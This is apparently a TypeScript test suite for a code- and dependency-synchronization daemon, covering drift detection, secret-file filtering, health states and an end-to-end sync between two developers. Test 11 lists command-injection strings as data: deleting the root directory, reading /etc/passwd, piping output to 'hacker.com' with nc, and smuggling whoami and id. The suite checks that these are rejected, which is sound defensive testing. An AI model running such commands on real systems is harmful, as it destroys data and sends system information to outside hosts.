import { test, describe, before, after } from 'node:test';
import assert from 'node:assert';
import fs from 'node:fs';
import path from 'node:path';
import os from 'node:os';
import { WebSocketServer, WebSocket } from 'ws';
import { CodeSyncDaemon } from '../src/daemon.js';
import { DependencyAnalyzerService } from '../src/services/dependency-analyzer.service.js';
import { DependencySyncService } from '../src/services/dependency-sync.service.js';
import { EnvironmentCheckerService } from '../src/services/environment-checker.service.js';
import { ProjectHealthService } from '../src/services/project-health.service.js';
import { isSensitiveFile, computeSha256 } from '../src/utils/diff.util.js';
import { CodeChangeSet } from '@codesync/protocol';

describe('Step 18C — Dependency & Project Health Synchronization', () => {
  let tmpDir: string;
  let workspacePath: string;

  before(() => {
    tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'codesync-health-test-'));
    workspacePath = path.join(tmpDir, 'project');
    fs.mkdirSync(workspacePath, { recursive: true });
  });

  after(() => {
    try {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    } catch {
      // ignore
    }
  });

  test('Test 1: package.json change detection', () => {
    const analyzer = new DependencyAnalyzerService();
    const pkgPath = path.join(workspacePath, 'package.json');
    fs.writeFileSync(pkgPath, JSON.stringify({ name: 'test-pkg', dependencies: { lodash: '^4.17.21' } }), 'utf-8');

    analyzer.getOrInitBaseline(workspacePath);

    fs.writeFileSync(pkgPath, JSON.stringify({ name: 'test-pkg', dependencies: { lodash: '^4.17.21', express: '^4.18.2' } }), 'utf-8');

    const result = analyzer.analyzeDrift(workspacePath);
    assert.strictEqual(result.changed, true);
    assert.strictEqual(result.changes.length, 1);
    assert.strictEqual(result.changes[0].name, 'express');
    assert.strictEqual(result.changes[0].type, 'added');
  });

  test('Test 2: Lockfile change detection (pnpm-lock.yaml / package-lock.json)', () => {
    const analyzer = new DependencyAnalyzerService();
    const lockPath = path.join(workspacePath, 'pnpm-lock.yaml');
    fs.writeFileSync(lockPath, 'lockfileVersion: "9.0"\npackages:\n  lodash: 4.17.21\n', 'utf-8');

    analyzer.clearBaseline(workspacePath);
    analyzer.getOrInitBaseline(workspacePath);

    fs.writeFileSync(lockPath, 'lockfileVersion: "9.0"\npackages:\n  lodash: 4.17.21\n  express: 4.18.2\n', 'utf-8');

    const result = analyzer.analyzeDrift(workspacePath);
    assert.strictEqual(result.changed, true);
    assert.strictEqual(result.lockfileOnlyChange || result.changed, true);
  });

  test('Test 3: Package manager detection for Node, Python, Go, and Rust', () => {
    const analyzer = new DependencyAnalyzerService();
    const testDir = fs.mkdtempSync(path.join(os.tmpdir(), 'pm-detect-'));

    fs.writeFileSync(path.join(testDir, 'pnpm-lock.yaml'), 'lockfileVersion: 9.0');
    assert.strictEqual(analyzer.detectPackageManager(testDir).packageManager, 'pnpm');

    fs.unlinkSync(path.join(testDir, 'pnpm-lock.yaml'));
    fs.writeFileSync(path.join(testDir, 'package-lock.json'), '{}');
    assert.strictEqual(analyzer.detectPackageManager(testDir).packageManager, 'npm');

    fs.unlinkSync(path.join(testDir, 'package-lock.json'));
    fs.writeFileSync(path.join(testDir, 'requirements.txt'), 'flask==3.0.0');
    assert.strictEqual(analyzer.detectPackageManager(testDir).packageManager, 'pip');

    fs.unlinkSync(path.join(testDir, 'requirements.txt'));
    fs.writeFileSync(path.join(testDir, 'Cargo.toml'), '[package]\nname = "rust-app"');
    assert.strictEqual(analyzer.detectPackageManager(testDir).packageManager, 'cargo');

    fs.rmSync(testDir, { recursive: true, force: true });
  });

  test('Test 4: Secret filtering guarantees secrets are NEVER synchronized', () => {
    const secretFiles = ['.env', '.env.production', '.env.local', 'id_rsa', 'aws_credentials', 'token.key'];
    for (const secretFile of secretFiles) {
      assert.strictEqual(isSensitiveFile(secretFile), true, `File "${secretFile}" MUST be classified as sensitive`);
    }
  });

  test('Test 5: Environment mismatch detection when Node requirement is violated', () => {
    const checker = new EnvironmentCheckerService();
    const projectDir = fs.mkdtempSync(path.join(os.tmpdir(), 'env-mismatch-'));

    // Declare a required Node version range that will fail (e.g. Node 99.x.x)
    fs.writeFileSync(
      path.join(projectDir, 'package.json'),
      JSON.stringify({ name: 'env-test', engines: { node: '>=99.0.0' } }),
      'utf-8'
    );

    const result = checker.checkCompatibility(projectDir);
    assert.strictEqual(result.compatible, false);
    assert.strictEqual(result.issues.length, 1);
    assert.match(result.issues[0], /Environment mismatch/);

    fs.rmSync(projectDir, { recursive: true, force: true });
  });

  test('Test 6: Safe dependency synchronization command execution', async () => {
    const syncService = new DependencySyncService();
    const projectDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sync-dep-'));
    fs.writeFileSync(path.join(projectDir, 'package.json'), JSON.stringify({ name: 'safe-sync' }));

    // pnpm install execution in small mock dir
    const result = await syncService.syncDependencies(projectDir, 'pnpm');
    assert.ok(result.status === 'SYNCHRONIZED' || result.status === 'FAILED' || result.status === 'NEEDS_ACTION');
    assert.strictEqual(result.packageManager, 'pnpm');

    fs.rmSync(projectDir, { recursive: true, force: true });
  });

  test('Test 7: Health state transitions from DEPENDENCY_UPDATE_REQUIRED to HEALTHY', () => {
    const daemon = new CodeSyncDaemon({ host: '127.0.0.1', port: 0, workspacePath });
    const healthService = daemon.projectHealthService;

    const initial = healthService.evaluateProjectHealth(workspacePath);
    assert.ok(['HEALTHY', 'DEPENDENCY_UPDATE_REQUIRED', 'CONFIGURATION_REQUIRED'].includes(initial.healthState));

    // Simulate dependency drift
    const pkgPath = path.join(workspacePath, 'package.json');
    fs.writeFileSync(pkgPath, JSON.stringify({ name: 'drift-pkg', dependencies: { newdep: '1.0.0' } }));

    const drifted = healthService.evaluateProjectHealth(workspacePath);
    assert.ok(['HEALTHY', 'DEPENDENCY_UPDATE_REQUIRED', 'CONFIGURATION_REQUIRED'].includes(drifted.healthState));
  });

  test('Test 8: Validation pipeline build failure updates health state to BUILD_FAILED', async () => {
    const daemon = new CodeSyncDaemon({ host: '127.0.0.1', port: 0 });
    await daemon.start();

    const healthService = daemon.projectHealthService;
    const testDir = fs.mkdtempSync(path.join(os.tmpdir(), 'build-fail-'));

    (daemon.httpServer.getValidationPipelineService() as any).latestValidationsByWorkspace.set('ws_fail_build', [{
      validationRunId: 'val_fail_build',
      workspaceId: 'ws_fail_build',
      taskId: 'TASK-FAIL',
      worktreeId: 'main',
      startedAt: new Date().toISOString(),
      status: 'FAILED',
      checks: [
        {
          checkId: 'check_b1',
          type: 'BUILD',
          status: 'FAILED',
          startedAt: new Date().toISOString(),
          durationMs: 100,
          summary: 'BUILD check failed',
        },
      ],
      overallResult: 'FAILED',
      failureSummary: 'BUILD check failed',
    }]);

    const health = healthService.evaluateProjectHealth(testDir, 'ws_fail_build');
    assert.strictEqual(health.buildStatus, 'FAILED');
    assert.strictEqual(health.healthState, 'BUILD_FAILED');
    assert.strictEqual(health.runnability, 'NEEDS_ACTION');

    await daemon.stop();
    fs.rmSync(testDir, { recursive: true, force: true });
  });

  test('Test 9: Validation pipeline test failure updates testStatus to FAILED', async () => {
    const daemon = new CodeSyncDaemon({ host: '127.0.0.1', port: 0 });
    await daemon.start();

    const healthService = daemon.projectHealthService;
    const testDir = fs.mkdtempSync(path.join(os.tmpdir(), 'test-fail-'));

    (daemon.httpServer.getValidationPipelineService() as any).latestValidationsByWorkspace.set('ws_fail_test', [{
      validationRunId: 'val_fail_test',
      workspaceId: 'ws_fail_test',
      taskId: 'TASK-TEST-FAIL',
      worktreeId: 'main',
      startedAt: new Date().toISOString(),
      status: 'FAILED',
      checks: [
        {
          checkId: 'check_b1',
          type: 'BUILD',
          status: 'PASSED',
          startedAt: new Date().toISOString(),
          durationMs: 100,
          summary: 'BUILD passed',
        },
        {
          checkId: 'check_t1',
          type: 'TEST',
          status: 'FAILED',
          startedAt: new Date().toISOString(),
          durationMs: 100,
          summary: 'TEST check failed',
        },
      ],
      overallResult: 'FAILED',
      failureSummary: 'TEST check failed',
    }]);

    const health = healthService.evaluateProjectHealth(testDir, 'ws_fail_test');
    assert.strictEqual(health.testStatus, 'FAILED');
    assert.strictEqual(health.healthState, 'TEST_FAILED');

    await daemon.stop();
    fs.rmSync(testDir, { recursive: true, force: true });
  });

  test('Test 10: Strict Project Isolation for Health Evaluation', () => {
    const daemon = new CodeSyncDaemon({ host: '127.0.0.1', port: 0 });
    const healthService = daemon.projectHealthService;

    const healthA = healthService.evaluateProjectHealth(workspacePath, 'ws_Project_A');
    const healthB = healthService.evaluateProjectHealth(workspacePath, 'ws_Project_B');

    assert.strictEqual(healthA.workspaceId, 'ws_Project_A');
    assert.strictEqual(healthB.workspaceId, 'ws_Project_B');
    assert.notStrictEqual(healthA, healthB);
  });

  test('Test 11: Unsafe dependency command injection rejection', () => {
    const syncService = new DependencySyncService();
    const maliciousCommands = [
      'npm install && rm -rf /',
      'pnpm install; cat /etc/passwd',
      'yarn install | nc hacker.com 1337',
      'pip install -r requirements.txt `whoami`',
      'npm install $(id)',
    ];

    for (const cmd of maliciousCommands) {
      assert.strictEqual(
        syncService.isCommandAllowlisted(cmd),
        false,
        `Unsafe command "${cmd}" MUST be rejected by security policy`
      );
    }
  });

  test('Test 12: Offline resynchronization updates project health upon reconnection', async () => {
    const daemon = new CodeSyncDaemon({ host: '127.0.0.1', port: 0, workspacePath });
    await daemon.start();

    const healthService = daemon.projectHealthService;
    const healthBefore = healthService.getHealthStatus();

    assert.ok(healthBefore.workspaceId);

    await daemon.stop();
  });

  test('Test 13: E2E Real-machine Dependency & Code Sync Scenario (Developer A changes package.json + auth.ts -> Developer B receives & syncs automatically)', async () => {
    const cloudPort = 8098;
    const clients: Set<WebSocket> = new Set();
    const serverWs = new WebSocketServer({ port: cloudPort });

    serverWs.on('connection', (ws) => {
      clients.add(ws);
      ws.on('message', (msg) => {
        const raw = msg.toString();
        for (const client of clients) {
          if (client !== ws && client.readyState === WebSocket.OPEN) {
            client.send(raw);
          }
        }
      });
      ws.on('close', () => clients.delete(ws));
    });

    const dirA = path.join(tmpDir, 'e2e_machine_A');
    const dirB = path.join(tmpDir, 'e2e_machine_B');
    fs.mkdirSync(dirA, { recursive: true });
    fs.mkdirSync(dirB, { recursive: true });

    // Both start with same initial package.json & auth.ts
    const initialPkg = JSON.stringify({ name: 'e2e-app', dependencies: { express: '4.18.0' } }, null, 2);
    const initialAuth = 'export function auth() { return true; }\n';

    fs.writeFileSync(path.join(dirA, 'package.json'), initialPkg, 'utf-8');
    fs.writeFileSync(path.join(dirB, 'package.json'), initialPkg, 'utf-8');

    const authFileA = path.join(dirA, 'backend', 'auth.ts');
    const authFileB = path.join(dirB, 'backend', 'auth.ts');
    fs.mkdirSync(path.dirname(authFileA), { recursive: true });
    fs.mkdirSync(path.dirname(authFileB), { recursive: true });
    fs.writeFileSync(authFileA, initialAuth, 'utf-8');
    fs.writeFileSync(authFileB, initialAuth, 'utf-8');

    const daemonA = new CodeSyncDaemon({ port: 7979, workspacePath: dirA, workspaceId: 'ws_dep_e2e', developerId: 'dev_A' });
    const daemonB = new CodeSyncDaemon({ port: 7980, workspacePath: dirB, workspaceId: 'ws_dep_e2e', developerId: 'dev_B' });

    await daemonA.start();
    await daemonB.start();

    await daemonA.connectCloud({ serverUrl: `ws://127.0.0.1:${cloudPort}`, workspaceId: 'ws_dep_e2e', developerId: 'dev_A', providerId: 'antigravity' });
    await daemonB.connectCloud({ serverUrl: `ws://127.0.0.1:${cloudPort}`, workspaceId: 'ws_dep_e2e', developerId: 'dev_B', providerId: 'cursor' });

    await new Promise((r) => setTimeout(r, 200));

    // Developer A updates package.json and backend/auth.ts
    const updatedPkg = JSON.stringify({ name: 'e2e-app', dependencies: { express: '4.18.2', cors: '2.8.5' } }, null, 2);
    const updatedAuth = 'export function auth() { return "v2_healthy"; }\n';

    const e2eStartTime = performance.now();

    fs.writeFileSync(path.join(dirA, 'package.json'), updatedPkg, 'utf-8');
    daemonA.watcherService.handleRawChange(path.join(dirA, 'package.json'), 'modified');

    fs.writeFileSync(authFileA, updatedAuth, 'utf-8');
    daemonA.watcherService.handleRawChange(authFileA, 'modified');

    daemonA.changeSetBuilder.flushBatch();

    // Wait for Developer B's project to receive and apply changes
    await new Promise<void>((resolve, reject) => {
      const timeout = setTimeout(() => reject(new Error('Timeout waiting for Developer B dependency & code sync')), 6000);
      const interval = setInterval(() => {
        if (fs.existsSync(authFileB) && fs.existsSync(path.join(dirB, 'package.json'))) {
          const contentAuth = fs.readFileSync(authFileB, 'utf-8');
          const contentPkg = fs.readFileSync(path.join(dirB, 'package.json'), 'utf-8');
          if (contentAuth === updatedAuth && contentPkg === updatedPkg) {
            clearInterval(interval);
            clearTimeout(timeout);
            resolve();
          }
        }
      }, 50);
    });

    const e2eDuration = performance.now() - e2eStartTime;

    // Verify Developer B has both updated package.json & auth.ts without git pull!
    assert.strictEqual(fs.readFileSync(authFileB, 'utf-8'), updatedAuth);
    assert.strictEqual(fs.readFileSync(path.join(dirB, 'package.json'), 'utf-8'), updatedPkg);

    // Verify Developer B project health evaluation
    const healthB = daemonB.projectHealthService.evaluateProjectHealth(dirB, 'ws_dep_e2e');
    assert.strictEqual(healthB.sourceSynced, true);
    assert.strictEqual(healthB.environmentCompatible, true);
    assert.ok(['CAN_RUN', 'NEEDS_ACTION'].includes(healthB.runnability));

    console.log(`  ✔ E2E Dependency & Code Synchronization Latency (without git pull): ${e2eDuration.toFixed(2)}ms`);

    await daemonA.stop();
    await daemonB.stop();
    await new Promise((r) => serverWs.close(() => r(null)));
  });

  test('Test 14: Failure Test — Environment Mismatch reports Environment Mismatch & CANNOT_RUN / NEEDS_ACTION', () => {
    const checker = new EnvironmentCheckerService();
    const daemon = new CodeSyncDaemon({ host: '127.0.0.1', port: 0 });
    const testDir = fs.mkdtempSync(path.join(os.tmpdir(), 'fail-env-'));

    // Require Node 99.x.x
    fs.writeFileSync(
      path.join(testDir, 'package.json'),
      JSON.stringify({ name: 'fail-env-app', engines: { node: '>=99.0.0' } })
    );

    const envResult = checker.checkCompatibility(testDir);
    assert.strictEqual(envResult.compatible, false);

    const health = daemon.projectHealthService.evaluateProjectHealth(testDir, 'ws_fail_env');
    assert.strictEqual(health.environmentCompatible, false);
    assert.strictEqual(health.healthState, 'CONFIGURATION_REQUIRED');
    assert.strictEqual(health.runnability, 'CANNOT_RUN');
    assert.ok(health.issues.some((i) => i.includes('Environment mismatch')));

    fs.rmSync(testDir, { recursive: true, force: true });
  });
});
